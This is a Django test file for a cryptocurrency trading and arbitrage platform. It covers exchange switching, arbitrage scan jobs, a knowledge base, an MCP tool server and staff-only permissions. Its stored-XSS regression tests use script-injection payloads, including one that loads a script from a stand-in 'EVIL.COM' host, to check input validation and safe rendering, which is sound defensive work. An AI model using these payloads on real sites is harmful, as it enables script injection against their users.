import json
import os
import tempfile
from datetime import timedelta
from decimal import Decimal
from pathlib import Path
from types import SimpleNamespace
from unittest import skipIf, skipUnless
from unittest.mock import patch

from django.contrib.auth.models import User
from django.test import TestCase
from django.utils import timezone

from apps.accounts.models import SystemGlobalSettings, UserTradingProfile
from apps.exchanges.models import ExchangeAccount, TradingPair
from apps.core.models import SystemHeartbeat
from apps.core.runtime_manager import RuntimeServiceManager
from apps.strategies.arbitrage import CrossExchangeArbitrageScanner
from apps.strategies.lab_jobs import LabJobManager
from apps.strategies.models import ArbScan, LabJob, StudioStrategy
from apps.strategies.studio import StrategyStudioService
from scripts.nautilus_mcp import handle_rpc


class MVPIntegrationTests(TestCase):
    def setUp(self):
        self.user = User.objects.create_user(username='mvp_trader', password='pw')
        UserTradingProfile.objects.create(user=self.user, has_completed_onboarding=True)
        self.client.force_login(self.user)

    def test_multi_exchange_list_and_keyless_switch(self):
        resp = self.client.get('/api/terminal/exchanges/?q=bin')
        self.assertEqual(resp.status_code, 200)
        self.assertIn('binance', resp.json()['exchanges'])

        sw = self.client.post(
            '/api/terminal/exchange-switch/',
            data=json.dumps({'exchange_id': 'okx'}),
            content_type='application/json',
        )
        self.assertEqual(sw.status_code, 200)
        payload = sw.json()
        self.assertTrue(payload['ok'])
        self.assertEqual(payload['account']['exchange_id'], 'okx')
        self.assertFalse(payload['account']['has_api_keys'])
        self.assertTrue(ExchangeAccount.objects.filter(user=self.user, exchange_id='okx').exists())

        bad = self.client.post(
            '/api/terminal/exchange-switch/',
            data=json.dumps({'exchange_id': 'nonexistent_ex_999'}),
            content_type='application/json',
        )
        self.assertEqual(bad.status_code, 400)

    def test_arbitrage_page_and_api_scan(self):
        # The synchronous debug path is staff-only; upgrade this user so the
        # sync scan branch stays covered.
        self.user.is_staff = True
        self.user.save(update_fields=['is_staff'])
        page = self.client.get('/arbitrage/')
        self.assertEqual(page.status_code, 200)
        self.assertContains(page, 'Межбиржевой арбитраж')

        mock_snaps = {
            'bybit': {'exchange': 'bybit', 'error': None, 'quotes': {'BTC/USDT:USDT': {'bid': 90000.0, 'ask': 90010.0, 'last': 90005.0, 'funding_rate': 0.0001}}},
            'binance': {'exchange': 'binance', 'error': None, 'quotes': {'BTC/USDT:USDT': {'bid': 90250.0, 'ask': 90260.0, 'last': 90255.0, 'funding_rate': 0.0005}}},
        }
        with patch('apps.strategies.arbitrage._fetch_exchange_snapshot', side_effect=lambda ex, syms: mock_snaps[ex]):
            resp = self.client.post(
                '/api/arbitrage/scan/',
                data=json.dumps({
                    'exchanges': ['bybit', 'binance'], 'symbols': ['BTC/USDT:USDT'],
                    'notional_usd': 1000, 'sync': True,
                }),
                content_type='application/json',
            )
        self.assertEqual(resp.status_code, 200)
        data = resp.json()
        self.assertTrue(data['ok'])
        self.assertTrue(data['job_id'])
        self.assertEqual(data['job']['status'], 'DONE')
        self.assertEqual(data['job']['result']['price_rows'], 1)
        self.assertEqual(
            len(ArbScan.objects.get().payload_json['price_opportunities']), 1,
        )

        # Persisted scan is immediately available on /arbitrage/
        page_cached = self.client.get('/arbitrage/')
        self.assertEqual(page_cached.status_code, 200)
        self.assertContains(page_cached, 'BTC/USDT:USDT')
        self.assertContains(page_cached, 'renderScanData(cachedScan, true)')

    def test_arbitrage_sync_flag_is_ignored_for_non_staff(self):
        self.assertFalse(self.user.is_staff)
        with patch.object(
            LabJobManager, 'enqueue_or_reuse',
            wraps=LabJobManager.enqueue_or_reuse,
        ) as enqueue:
            resp = self.client.post(
                '/api/arbitrage/scan/',
                data=json.dumps({
                    'exchanges': ['binance'], 'symbols': ['BTC/USDT:USDT'],
                    'sync': True,
                }),
                content_type='application/json',
            )
        self.assertEqual(resp.status_code, 202)
        self.assertFalse(enqueue.call_args.kwargs['run_sync'])
        job = LabJob.objects.get(id=resp.json()['job_id'])
        self.assertNotEqual(job.status, 'DONE')

    def test_arbitrage_scan_enqueues_job_and_page_shows_last_scan(self):
        account = ExchangeAccount.objects.create(
            user=self.user, name='Bybit', exchange_id='bybit',
        )
        resp = self.client.post('/api/arbitrage/scan/', data=json.dumps({
            'exchanges': ['binance'], 'symbols': ['BTC/USDT:USDT'],
        }), content_type='application/json')
        self.assertEqual(resp.status_code, 202)
        payload = resp.json()
        self.assertTrue(payload['job_id'])
        job = LabJob.objects.get(id=payload['job_id'])
        self.assertEqual(job.kind, 'arb_scan')
        self.assertEqual(job.account_id, account.id)
        self.assertEqual(job.created_by_id, self.user.id)

        page = self.client.get('/arbitrage/?account_id=%s' % account.id)
        self.assertContains(page, 'История сканов')
        self.assertContains(page, 'Открыть в терминале')

    def test_arb_scan_executor_passes_global_settings_to_scanner(self):
        account = ExchangeAccount.objects.create(
            user=self.user, name='Bybit', exchange_id='bybit',
        )
        job, reused = LabJobManager.enqueue_or_reuse(
            kind='arb_scan', account=account, user_id=self.user.id,
            params={'exchanges': ['binance'], 'symbols': ['BTC/USDT:USDT']},
        )
        self.assertFalse(reused)
        settings = SimpleNamespace(
            arb_min_net_spread_pct=Decimal('0.99'),
            arb_min_profit_usd=Decimal('77'),
            arb_fee_round_trip_pct=Decimal('0.33'),
        )
        payload = {
            'exchanges': ['binance'], 'symbols': ['BTC/USDT:USDT'],
            'quotes_count': 2, 'exchange_errors': {},
            'price_opportunities': [], 'funding_opportunities': [],
            'scanned_at': '12:00:00 UTC', 'created_at': '2026-11-28T12:00:00+00:00',
        }
        with patch(
            'apps.accounts.models.SystemGlobalSettings.get_settings',
            return_value=settings,
        ), patch(
            'apps.strategies.arbitrage.CrossExchangeArbitrageScanner.scan',
            return_value=payload,
        ) as mock_scan:
            summary = LabJobManager._execute_arb_scan(job)

        self.assertIs(mock_scan.call_args.kwargs['settings'], settings)
        self.assertEqual(mock_scan.call_args.kwargs['exchanges'], ['binance'])
        self.assertEqual(mock_scan.call_args.kwargs['symbols'], ['BTC/USDT:USDT'])
        self.assertTrue(summary['ok'])

    def test_arb_scan_executor_persists_scan_result(self):
        account = ExchangeAccount.objects.create(
            user=self.user, name='Bybit', exchange_id='bybit',
        )
        job, _ = LabJobManager.enqueue_or_reuse(
            kind='arb_scan', account=account, user_id=self.user.id, params={},
        )
        payload = {
            'exchanges': ['binance'], 'symbols': ['BTC/USDT:USDT'],
            'quotes_count': 4,
            'exchange_errors': {'okx': 'HTTP 500'},
            'price_opportunities': [{'symbol': 'BTC/USDT:USDT', 'actionable': True}],
            'funding_opportunities': [{
                'symbol': 'BTC/USDT:USDT', 'actionable': False,
                'interval_source': 'fallback_8h', 'interval_hours': 8,
            }],
            'scanned_at': '12:00:00 UTC', 'created_at': '2026-11-28T12:00:00+00:00',
        }
        with patch(
            'apps.accounts.models.SystemGlobalSettings.get_settings',
        ), patch(
            'apps.strategies.arbitrage.CrossExchangeArbitrageScanner.scan',
            return_value=payload,
        ):
            summary = LabJobManager._execute_arb_scan(job)

        row = ArbScan.objects.get()
        self.assertEqual(row.quotes_count, 4)
        self.assertEqual(row.exchange_errors, {'okx': 'HTTP 500'})
        self.assertEqual(row.payload_json['quotes_count'], 4)
        self.assertEqual(summary['quotes_count'], 4)
        self.assertEqual(summary['actionable'], 1)
        self.assertEqual(row.payload_json['exchange_errors'], {'okx': 'HTTP 500'})

    def test_arbitrage_page_marks_fallback_interval_and_exchange_errors(self):
        ArbScan.objects.create(
            quotes_count=2,
            payload_json={
                'scanned_at': '12:00:00 UTC',
                'symbols': ['BTC/USDT:USDT'],
                'funding_opportunities': [{
                    'symbol': 'BTC/USDT:USDT', 'interval_source': 'fallback_8h',
                    'interval_hours': 8, 'net_apr_pct': 11.25, 'actionable': True,
                }],
            },
            exchange_errors={'okx': 'Timeout while fetching tickers'},
        )
        resp = self.client.get('/arbitrage/')
        self.assertContains(resp, 'interval=8h (по умолчанию)')
        self.assertContains(resp, 'Timeout while fetching tickers')
        self.assertContains(resp, 'История сканов')

    # ------------------------------------------------------------------
    # H-04: Stored XSS remediation — regression tests
    # ------------------------------------------------------------------

    def test_h04_api_scan_rejects_malicious_symbol_payload(self):
        """POST /api/arbitrage/scan/ with uppercase XSS payload returns 400, no job/ArbScan."""
        malicious = '</SCRIPT><SCRIPT SRC=//EVIL.COM/X.JS></SCRIPT>'
        resp = self.client.post(
            '/api/arbitrage/scan/',
            data=json.dumps({
                'exchanges': ['binance'],
                'symbols': [malicious],
            }),
            content_type='application/json',
        )
        self.assertEqual(resp.status_code, 400)
        self.assertEqual(LabJob.objects.count(), 0)
        self.assertEqual(ArbScan.objects.count(), 0)

    def test_h04_scanner_rejects_invalid_symbols_before_fetch(self):
        """CrossExchangeArbitrageScanner.scan rejects invalid symbols before _fetch_exchange_snapshot."""
        from apps.strategies.arbitrage import validate_arb_symbol, validate_arb_symbols

        # Valid symbols pass
        self.assertEqual(validate_arb_symbol('BTC/USDT:USDT'), 'BTC/USDT:USDT')
        self.assertEqual(validate_arb_symbol('btc/usdt'), 'BTC/USDT')
        self.assertEqual(validate_arb_symbol('ETH-USD'), 'ETH-USD')
        self.assertEqual(validate_arb_symbols(['BTC/USDT:USDT', 'ETH/USDT']), ['BTC/USDT:USDT', 'ETH/USDT'])

        # Malicious/invalid symbols rejected
        for bad in (
            '</SCRIPT><SCRIPT SRC=//EVIL.COM/X.JS></SCRIPT>',
            '<script>alert(1)</script>',
            'BTC/USDT&EVIL',
            'BTC/USDT"onload=alert(1)',
            "BTC/USDT'",
            'BTC/USDT`',
            'BTC/USDT evil',
            'BTC/USDT\tevil',
            'BTC/USDT\nevil',
            '',
            '   ',
            'A' * 200,  # too long
        ):
            with self.subTest(bad=bad[:40]):
                with self.assertRaises(ValueError):
                    validate_arb_symbol(bad)

        # scan() rejects before calling _fetch_exchange_snapshot
        with patch('apps.strategies.arbitrage._fetch_exchange_snapshot') as mock_fetch:
            with self.assertRaises(ValueError):
                CrossExchangeArbitrageScanner.scan(
                    exchanges=['binance'],
                    symbols=['</SCRIPT><SCRIPT SRC=//EVIL.COM/X.JS></SCRIPT>'],
                )
            mock_fetch.assert_not_called()

    def test_h04_execute_arb_scan_rejects_malicious_scanner_result(self):
        """_execute_arb_scan with mocked malicious scanner result raises ValueError, no ArbScan row."""
        account = ExchangeAccount.objects.create(
            user=self.user, name='Bybit', exchange_id='bybit',
        )
        job, _ = LabJobManager.enqueue_or_reuse(
            kind='arb_scan', account=account, user_id=self.user.id,
            params={'exchanges': ['binance'], 'symbols': ['BTC/USDT:USDT']},
        )
        malicious_payload = {
            'exchanges': ['binance'],
            'symbols': ['</SCRIPT><SCRIPT SRC=//EVIL.COM/X.JS></SCRIPT>'],
            'quotes_count': 2,
            'exchange_errors': {},
            'price_opportunities': [{'symbol': '</SCRIPT><SCRIPT SRC=//EVIL.COM/X.JS></SCRIPT>', 'actionable': True}],
            'funding_opportunities': [],
            'scanned_at': '12:00:00 UTC',
            'created_at': '2026-11-28T12:00:00+00:00',
        }
        with patch(
            'apps.accounts.models.SystemGlobalSettings.get_settings',
        ), patch(
            'apps.strategies.arbitrage.CrossExchangeArbitrageScanner.scan',
            return_value=malicious_payload,
        ):
            with self.assertRaises(ValueError):
                LabJobManager._execute_arb_scan(job)
        self.assertEqual(ArbScan.objects.count(), 0)

    def test_h04_legacy_arb_scan_row_cannot_break_out_of_script(self):
        """Legacy ArbScan row with malicious payload renders safely via json_script."""
        malicious = '</SCRIPT><SCRIPT SRC=//EVIL.COM/X.JS></SCRIPT>'
        ArbScan.objects.create(
            quotes_count=1,
            payload_json={
                'scanned_at': '12:00:00 UTC',
                'symbols': [malicious],
                'price_opportunities': [{'symbol': malicious, 'actionable': False}],
                'funding_opportunities': [],
                'exchange_errors': {},
            },
            exchange_errors={},
        )
        resp = self.client.get('/arbitrage/')
        self.assertEqual(resp.status_code, 200)
        html = resp.content.decode('utf-8')

        # No literal executable closing-script payload (case-insensitive)
        self.assertNotIn('</script><script src=//evil.com', html.lower())

        # Template no longer uses cached_scan_json|safe
        self.assertNotIn('cached_scan_json|safe', html)

        # Extract the json_script content and verify it is safe
        import re as _re
        m = _re.search(
            r'<script id="cached-scan-data" type="application/json">(.*?)</script>',
            html, _re.DOTALL,
        )
        self.assertIsNotNone(m, 'json_script element not found')
        json_content = m.group(1)
        # No raw < or > characters in the JSON content
        self.assertNotIn('<', json_content)
        self.assertNotIn('>', json_content)
        # Parseable JSON
        parsed = json.loads(json_content)
        self.assertIsInstance(parsed, dict)
        # Malicious string present only as inert data (escaped)
        self.assertIn('EVIL.COM', json_content)

    def test_h04_non_staff_enqueue_behavior_preserved(self):
        """Non-staff users can still enqueue scans with valid symbols."""
        self.assertFalse(self.user.is_staff)
        with patch.object(
            LabJobManager, 'enqueue_or_reuse',
            wraps=LabJobManager.enqueue_or_reuse,
        ) as enqueue:
            resp = self.client.post(
                '/api/arbitrage/scan/',
                data=json.dumps({
                    'exchanges': ['binance'],
                    'symbols': ['BTC/USDT:USDT'],
                    'sync': True,
                }),
                content_type='application/json',
            )
        self.assertEqual(resp.status_code, 202)
        self.assertFalse(enqueue.call_args.kwargs['run_sync'])
        job = LabJob.objects.get(id=resp.json()['job_id'])
        self.assertNotEqual(job.status, 'DONE')


    def test_knowledge_page_and_rag_api(self):
        with tempfile.TemporaryDirectory() as tmp:
            with patch('apps.decision.rag._memory_root', return_value=Path(tmp)):
                page = self.client.get('/knowledge/')
                self.assertEqual(page.status_code, 200)
                self.assertContains(page, 'База знаний')

                add = self.client.post(
                    '/api/knowledge/note/',
                    data=json.dumps({'action': 'add', 'title': 'FOMC', 'body': 'Ставка без изменений', 'category': 'macro'}),
                    content_type='application/json',
                )
                self.assertEqual(add.status_code, 200)
                search = self.client.get('/api/knowledge/search/?q=FOMC')
                self.assertEqual(search.status_code, 200)
                self.assertEqual(len(search.json()['results']), 1)

                fund = self.client.get('/api/knowledge/fundamentals/?symbol=BTC/USDT:USDT')
                self.assertEqual(fund.status_code, 200)
                payload = fund.json()
                self.assertTrue(payload['ok'])
                self.assertIn('fundamentals', payload)
                self.assertIn('analogs', payload)
                self.assertIn('arbiter_explain', payload)
                self.assertIn('series_trace', payload)
                self.assertIn('geo_events', payload)
                self.assertIn('human', payload)
                self.assertContains(page, 'Влияние на SignalArbiter')
                self.assertContains(page, 'Исторические аналоги')

                self.user.is_staff = True
                self.user.save(update_fields=['is_staff'])
                with patch(
                    'apps.market_data.fundamentals_ingestion.FundamentalIngestionService.sync_all',
                    return_value={'total_count': 42, 'errors': {}},
                ), patch(
                    'apps.decision.vector_store.index_rag_documents',
                    return_value={'chunks_indexed': 7},
                ):
                    sync_resp = self.client.post(
                        '/api/knowledge/fundamentals/',
                        data=json.dumps({'action': 'sync', 'symbol': 'BTC/USDT:USDT'}),
                        content_type='application/json',
                    )
                self.assertEqual(sync_resp.status_code, 200)
                self.assertEqual(sync_resp.json()['sync']['total_count'], 42)
                self.assertEqual(sync_resp.json()['rag_index']['chunks_indexed'], 7)

    def test_geo_events_put_russian_news_first(self):
        from datetime import datetime, timezone

        from apps.market_data.models import GeopoliticalEvent

        now = datetime.now(timezone.utc)
        GeopoliticalEvent.objects.create(
            external_id='en-1',
            source='gdelt',
            event_date=now.date(),
            published_at=now,
            region='middle_east',
            topic='armed_conflict',
            title='Israeli strike kills two near Gaza',
            severity=5,
        )
        GeopoliticalEvent.objects.create(
            external_id='ru-1',
            source='gdelt',
            event_date=now.date(),
            published_at=now,
            region='middle_east',
            topic='oil_energy',
            title='В Ормузском проливе горят два танкера',
            severity=2,
        )
        GeopoliticalEvent.objects.create(
            external_id='uk-1',
            source='gdelt',
            event_date=now.date(),
            published_at=now,
            region='eastern_europe',
            topic='armed_conflict',
            title='Зеленський дав військовим сигнал',
            severity=4,
        )

        resp = self.client.get('/api/knowledge/fundamentals/?symbol=BTC/USDT:USDT')
        self.assertEqual(resp.status_code, 200)
        events = resp.json()['geo_events']
        self.assertTrue(events)
        self.assertTrue(events[0]['is_russian'])
        self.assertEqual(events[0]['title'], 'В Ормузском проливе горят два танкера')

        by_title = {e['title']: e for e in events}
        self.assertFalse(by_title['Зеленський дав військовим сигнал']['is_russian'])
        self.assertFalse(by_title['Israeli strike kills two near Gaza']['is_russian'])
        # Русские события стоят раньше англоязычных и украинских.
        positions = [i for i, e in enumerate(events) if e['is_russian']]
        self.assertEqual(positions, list(range(len(positions))))

    def test_agents_page_and_mcp_stdio_rpc(self):
        page = self.client.get('/agents/')
        self.assertEqual(page.status_code, 200)
        self.assertContains(page, 'nautilus_mcp.py')

        init_resp = handle_rpc({'jsonrpc': '2.0', 'id': 1, 'method': 'initialize'}, username=self.user.username)
        self.assertEqual(init_resp['result']['serverInfo']['name'], 'nautilus-mcp')

        tools_resp = handle_rpc({'jsonrpc': '2.0', 'id': 2, 'method': 'tools/list'}, username=self.user.username)
        tool_names = [t['name'] for t in tools_resp['result']['tools']]
        self.assertIn('nautilus_get_watchlist', tool_names)
        self.assertIn('nautilus_scan_arbitrage', tool_names)
        self.assertIn('nautilus_open_trade', tool_names)

        watch_resp = handle_rpc(
            {'jsonrpc': '2.0', 'id': 3, 'method': 'tools/call', 'params': {'name': 'nautilus_get_watchlist', 'arguments': {}}},
            username=self.user.username,
        )
        parsed = json.loads(watch_resp['result']['content'][0]['text'])
        self.assertIn('BTC/USDT:USDT', parsed['pairs'])

    def test_system_services_api_start_stop_and_history(self):
        self.user.is_staff = True
        self.user.save(update_fields=['is_staff'])
        st = self.client.get('/api/system/services/')
        self.assertEqual(st.status_code, 200)
        self.assertIn('scheduler', st.json()['services'])
        self.assertIn('arbitrage_rss', st.json()['services'])
        self.assertIn('sync_history', st.json()['services'])

        from types import SimpleNamespace
        fake_session = SimpleNamespace(
            verify_cycle=lambda: True, release=lambda: None,
            event_sink=None, handle=None,
        )
        with patch('apps.core.runtime_manager.RuntimeServiceManager._run_scheduler_once', return_value='ok'), \
             patch('apps.core.runtime_manager._open_runtime_lease_session',
                   return_value=fake_session):
            r1 = self.client.post(
                '/api/system/services/',
                data=json.dumps({'service': 'scheduler', 'action': 'start', 'interval_min': 5}),
                content_type='application/json',
            )
            self.assertEqual(r1.status_code, 200)
            r2 = self.client.post(
                '/api/system/services/',
                data=json.dumps({'service': 'scheduler', 'action': 'stop'}),
                content_type='application/json',
            )
            self.assertEqual(r2.status_code, 200)
            self.assertFalse(r2.json()['services']['scheduler']['running'])

        with patch('apps.core.runtime_manager.call_command') as mock_cmd:
            r3 = self.client.post(
                '/api/system/services/',
                data=json.dumps({'service': 'sync_history', 'days': 30, 'timeframe': '4h'}),
                content_type='application/json',
            )
            self.assertEqual(r3.status_code, 200)
            self.assertTrue(r3.json()['ok'])

    def test_system_services_api_fundamentals_start_stop(self):
        self.user.is_staff = True
        self.user.save(update_fields=['is_staff'])
        self.addCleanup(RuntimeServiceManager.stop_loop, 'fundamentals')

        # `start_loop(interval_min=30)` mutates process-global manager state.
        # `stop_loop` does not restore the configured interval, so without this
        # cleanup later tests observe 30 instead of the default 60.
        original_interval = RuntimeServiceManager._state['fundamentals']['interval_min']

        def restore_interval():
            RuntimeServiceManager._state['fundamentals']['interval_min'] = original_interval

        self.addCleanup(restore_interval)

        st = self.client.get('/api/system/services/')
        self.assertEqual(st.status_code, 200)
        self.assertIn('fundamentals', st.json()['services'])

        with patch('apps.core.runtime_manager.RuntimeServiceManager._run_fundamentals_once', return_value='ok'):
            r1 = self.client.post(
                '/api/system/services/',
                data=json.dumps({'service': 'fundamentals', 'action': 'start', 'interval_min': 30}),
                content_type='application/json',
            )
            self.assertEqual(r1.status_code, 200)
            self.assertTrue(r1.json()['services']['fundamentals']['running'])
            self.assertEqual(r1.json()['services']['fundamentals']['interval_min'], 30)

            r2 = self.client.post(
                '/api/system/services/',
                data=json.dumps({'service': 'fundamentals', 'action': 'stop'}),
                content_type='application/json',
            )
            self.assertEqual(r2.status_code, 200)
            self.assertFalse(r2.json()['services']['fundamentals']['running'])

    def test_sync_history_accepts_symbol_list(self):
        self.user.is_staff = True
        self.user.save(update_fields=['is_staff'])
        account = ExchangeAccount.objects.create(
            user=self.user, name='Bybit', exchange_id='bybit',
        )
        pair = TradingPair.objects.create(
            exchange=account, symbol='BTC/USDT:USDT', base_asset='BTC', quote_asset='USDT',
        )
        with patch('apps.execution.mvp_views.RuntimeServiceManager.start_history_sync') as mock_start:
            mock_start.return_value = {'running': False, 'last_status': 'Ожидает'}
            resp = self.client.post(
                '/api/system/services/',
                data=json.dumps({
                    'service': 'sync_history', 'days': 30,
                    'symbols': [pair.symbol],
                }),
                content_type='application/json',
            )
        mock_start.assert_called_once_with(days=30, timeframe='4h', symbols=[pair.symbol])
        self.assertEqual(resp.status_code, 200)
        self.assertIn('running', resp.json()['services']['sync_history'])

    def test_studio_run_preview_uses_arbiter_with_account(self):
        cfg = {
            'id': 'preview_test',
            'name': 'Превью',
            'timeframe': '4h',
            'min_votes': 1,
            'rules': {'ema_trend': {'enabled': True, 'period': 50}},
        }
        live = {'action': 'HOLD', 'symbol': 'BTC/USDT:USDT', 'arbiter': {'label': 'Проверка'}}
        with patch(
            'apps.execution.mvp_views.StrategyStudioService.evaluate_with_arbiter',
            return_value=live,
        ) as mock_eval, patch(
            'apps.execution.mvp_views.StrategyStudioService.backtest',
            return_value={'ok': True},
        ):
            resp = self.client.post(
                '/api/studio/run/',
                data=json.dumps({'strategy': cfg, 'symbol': 'BTC/USDT:USDT'}),
                content_type='application/json',
            )

        self.assertEqual(resp.status_code, 200)
        data = resp.json()
        self.assertTrue(data['ok'])
        self.assertEqual(data['live']['arbiter']['label'], 'Проверка')
        args = mock_eval.call_args.args
        self.assertEqual(args[0], cfg)
        self.assertEqual(args[1].symbol, 'BTC/USDT:USDT')
        self.assertEqual(args[2].user, self.user)
        self.assertIsNotNone(mock_eval.call_args.kwargs['settings'])

    def test_studio_walk_forward_button_enqueues_job(self):
        self.user.is_staff = True
        self.user.save(update_fields=['is_staff'])
        self.client.force_login(self.user)
        resp = self.client.post('/api/studio/strategies/', data=json.dumps({
            'action': 'walk_forward', 'symbol': 'BTC/USDT:USDT', 'id': 'preset_triple_st',
        }), content_type='application/json')
        assert resp.json()['job_id']
        assert LabJob.objects.filter(kind='research_wf').exists()


class StudioBadgeTests(TestCase):
    """The terminal badge must follow the global strategy mode, not preset.active."""

    def setUp(self):
        self.user = User.objects.create_user(username='studio_badge_user', password='pw')
        UserTradingProfile.objects.create(user=self.user, has_completed_onboarding=True)
        self.client.force_login(self.user)
        self.gs = SystemGlobalSettings.get_settings()

    def _set_mode(self, mode):
        self.gs.strategy_mode = mode
        self.gs.save(update_fields=['strategy_mode'])
        return self.client.get('/strategies/?account_id=1')

    def test_studio_badge_matches_global_mode(self):
        # AUTO never shows a lying badge and explains dynamic selection instead.
        resp = self._set_mode('AUTO')
        self.assertNotContains(resp, 'АКТИВНА В ТЕРМИНАЛЕ')
        self.assertContains(resp, 'AUTO')
        self.assertContains(resp, 'динамически')
        self.assertEqual(json.loads(resp.context['effective_active_ids']), [])

    def test_studio_badge_single_mode_marks_only_matching_preset(self):
        resp = self._set_mode('TRIPLE_SUPERTREND')
        self.assertContains(resp, 'АКТИВНА В ТЕРМИНАЛЕ')
        self.assertEqual(resp.context['active_mode'], 'TRIPLE_SUPERTREND')
        self.assertEqual(json.loads(resp.context['effective_active_ids']), ['preset_triple_st'])

    def test_studio_badge_all_mode_uses_set_label(self):
        resp = self._set_mode('ALL')
        self.assertContains(resp, 'В НАБОРЕ ALL')
        self.assertNotContains(resp, 'АКТИВНА В ТЕРМИНАЛЕ')
        self.assertEqual(set(json.loads(resp.context['effective_active_ids'])), {
            'preset_triple_st',
            'preset_trend_breakout',
            'preset_volatility_squeeze',
            'preset_mean_reversion',
            'preset_moderate_trend',
        })

    def test_studio_badge_studio_active_marks_custom_preset(self):
        StrategyStudioService.save_strategy({
            'id': 'custom_badge_test',
            'name': 'Кастомный ансамбль',
            'timeframe': '4h',
            'min_votes': 2,
            'rules': {'ema_trend': {'enabled': True, 'period': 50}},
            'active': True,
        })
        StrategyStudioService.set_active('custom_badge_test')
        resp = self._set_mode('STUDIO_ACTIVE')
        self.assertContains(resp, 'АКТИВНА В ТЕРМИНАЛЕ')
        self.assertEqual(json.loads(resp.context['effective_active_ids']), ['custom_badge_test'])

    def test_studio_badge_studio_active_follows_terminal_active_strategy(self):
        # Терминал берёт первую активную конфигурацию; бейдж не должен
        # помечать остальные активные пресеты.
        for suffix in ('a', 'b'):
            StrategyStudioService.save_strategy({
                'id': f'custom_badge_{suffix}',
                'name': f'Кастомный ансамбль {suffix}',
                'timeframe': '4h',
                'min_votes': 2,
                'rules': {'ema_trend': {'enabled': True, 'period': 50}},
                'active': True,
            })
        StudioStrategy.objects.filter(builtin=True).update(is_active=False)
        active = StrategyStudioService.get_active_strategy()
        self.assertEqual(active['id'], 'custom_badge_a')
        resp = self._set_mode('STUDIO_ACTIVE')
        self.assertEqual(json.loads(resp.context['effective_active_ids']), ['custom_badge_a'])

    def test_studio_badge_all_mode_explains_live_gate(self):
        resp = self._set_mode('ALL')
        self.assertContains(resp, 'всех 6 стратегий')
        self.assertContains(resp, 'fw-v1')

    def test_fixed_modes_do_not_claim_dynamic_selection(self):
        for mode in ('FUNDING_SQUEEZE', 'CARRY_ONLY'):
            resp = self._set_mode(mode)
            self.assertNotContains(resp, 'выбираются динамически')
            self.assertContains(resp, mode)


class GlobalAdminEndpointPermissionTests(TestCase):
    """Global controls must not be reachable by an ordinary authenticated user."""

    def setUp(self):
        self.user = User.objects.create_user(username='gate_user', password='pw')
        self.client.force_login(self.user)

    def _post_json(self, url, payload):
        return self.client.post(
            url, data=json.dumps(payload), content_type='application/json',
        )

    def test_staff_controls_hidden_from_regular_user(self):
        UserTradingProfile.objects.update_or_create(
            user=self.user, defaults={'has_completed_onboarding': True},
        )
        html = self.client.get('/overview/').content.decode('utf-8', 'replace')
        self.assertNotIn('id="btnSvcScheduler"', html)
        self.assertNotIn('id="btnSvcArb"', html)
        self.assertNotIn('id="btnSvcHistory"', html)

    def test_non_staff_cannot_control_background_services(self):
        response = self._post_json(
            '/api/system/services/', {'service': 'scheduler', 'action': 'start'},
        )
        self.assertEqual(response.status_code, 403)

    def test_non_staff_cannot_change_global_knowledge_sources(self):
        response = self._post_json(
            '/api/knowledge/sources/',
            {'action': 'add', 'kind': 'rss', 'name': 'test', 'url': 'https://example.com/rss'},
        )
        self.assertEqual(response.status_code, 403)
        fund_post = self._post_json('/api/knowledge/fundamentals/', {'action': 'sync'})
        self.assertEqual(fund_post.status_code, 403)

    def test_non_staff_cannot_change_global_advisor_config(self):
        response = self._post_json('/api/advisor/config/', {'provider': 'google'})
        self.assertEqual(response.status_code, 403)

    def test_non_staff_can_still_read_status_and_config(self):
        for url in (
            '/api/system/services/',
            '/api/knowledge/sources/',
            '/api/knowledge/fundamentals/',
            '/api/advisor/config/',
        ):
            with self.subTest(url=url):
                self.assertEqual(self.client.get(url).status_code, 200)

    def test_staff_can_control_background_services(self):
        from types import SimpleNamespace
        fake_session = SimpleNamespace(
            verify_cycle=lambda: True, release=lambda: None,
            event_sink=None, handle=None,
        )
        self.user.is_staff = True
        self.user.save(update_fields=['is_staff'])
        with patch('apps.core.runtime_manager.RuntimeServiceManager._run_scheduler_once', return_value='ok'), \
             patch('apps.core.runtime_manager._open_runtime_lease_session',
                   return_value=fake_session):
            started = self._post_json(
                '/api/system/services/', {'service': 'scheduler', 'action': 'start'},
            )
            self.assertEqual(started.status_code, 200)
            stopped = self._post_json(
                '/api/system/services/', {'service': 'scheduler', 'action': 'stop'},
            )
        self.assertEqual(stopped.status_code, 200)


class SchedulerOnceJobTests(TestCase):
    def setUp(self):
        from types import SimpleNamespace
        self.user = User.objects.create_user(username='sched_once_user', password='pw')
        self.account = ExchangeAccount.objects.create(
            user=self.user, name='Paper', exchange_id='bybit',
        )
        fake_session = SimpleNamespace(
            verify_cycle=lambda: True, release=lambda: None,
            event_sink=None, handle=None,
        )
        patcher = patch('apps.strategies.lab_jobs._open_scheduler_once_lease_session',
                        return_value=fake_session)
        patcher.start()
        self.addCleanup(patcher.stop)

    def _job(self):
        return LabJob.objects.create(
            kind='scheduler_once', account=self.account, params_hash='once',
            params_json={}, status='QUEUED', stage='queued', created_by_id=self.user.id,
        )

    def test_executor_reads_counters_from_heartbeat(self):
        def fake_run():
            SystemHeartbeat.objects.update_or_create(
                name='market_data_scheduler',
                defaults={'last_seen': timezone.now(), 'details': {
                    'pairs_updated': 7, 'signals_found': 2, 'carry_opened': 1,
                }},
            )
            return 7

        with patch(
            'apps.core.runtime_manager.RuntimeServiceManager.external_scheduler_active',
            return_value=False,
        ), patch('apps.market_data.tasks.run_market_data_scheduler', side_effect=fake_run):
            result = LabJobManager._execute_scheduler_once(self._job())
        self.assertEqual(
            result, {'ok': True, 'updated': 7, 'signals': 2, 'carry_opened': 1},
        )

    def test_executor_refuses_when_external_worker_active(self):
        with patch(
            'apps.core.runtime_manager.RuntimeServiceManager.external_scheduler_active',
            return_value=True,
        ), patch('apps.market_data.tasks.run_market_data_scheduler') as run_scheduler:
            with self.assertRaises(RuntimeError):
                LabJobManager._execute_scheduler_once(self._job())
        run_scheduler.assert_not_called()

    def test_enqueue_run_sync_dispatches_scheduler_once(self):
        with patch(
            'apps.core.runtime_manager.RuntimeServiceManager.external_scheduler_active',
            return_value=False,
        ), patch('apps.market_data.tasks.run_market_data_scheduler', return_value=0):
            job, reused = LabJobManager.enqueue_or_reuse(
                kind='scheduler_once', account=self.account, params={},
                user_id=self.user.id, run_sync=True,
            )
        job.refresh_from_db()
        self.assertFalse(reused)
        self.assertEqual(job.kind, 'scheduler_once')
        self.assertEqual(job.status, 'DONE')
        self.assertEqual(job.result_json['updated'], 0)
        self.assertEqual(job.result_json['signals'], 0)
